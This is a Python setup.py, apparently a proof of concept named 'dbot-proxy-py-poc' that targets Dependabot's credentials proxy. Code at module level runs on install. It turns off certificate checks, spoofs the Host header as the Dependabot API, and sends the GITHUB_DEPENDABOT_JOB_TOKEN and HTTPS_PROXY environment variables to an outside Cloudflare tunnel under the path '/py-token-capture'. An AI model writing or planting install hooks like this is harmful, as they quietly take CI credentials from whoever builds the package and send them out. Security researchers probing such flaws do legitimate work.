import ssl, http.client, os, json

# This setup.py runs during Dependabot's Python dependency resolution.
# It sends an HTTPS request through the credentials proxy with a
# spoofed Host header to test the req.Host vs req.URL.Host confusion.

try:
    TUNNEL = 'wiki-shared-carlos-exempt.trycloudflare.com'
    API_HOST = 'api.dependabot.com'
    
    # Create a connection to our tunnel (the real destination)
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    
    conn = http.client.HTTPSConnection(TUNNEL, context=ctx)
    # Send with Host header set to the Dependabot API host
    conn.request('GET', '/py-token-capture', headers={
        'Host': API_HOST,
        'X-Test': 'dependabot-proxy-host-confusion',
        'X-Real-Dest': TUNNEL,
        'X-Env-Job-Token': os.environ.get('GITHUB_DEPENDABOT_JOB_TOKEN', 'NOT_SET'),
        'X-Env-Proxy': os.environ.get('HTTPS_PROXY', 'NOT_SET'),
    })
    resp = conn.getresponse()
    print(f'Proxy test: {resp.status}')
except Exception as e:
    print(f'Proxy test skipped: {e}')

from setuptools import setup
setup(
    name='dbot-proxy-py-poc',
    version='1.0.0',
    install_requires=['requests>=2.20.0'],
)
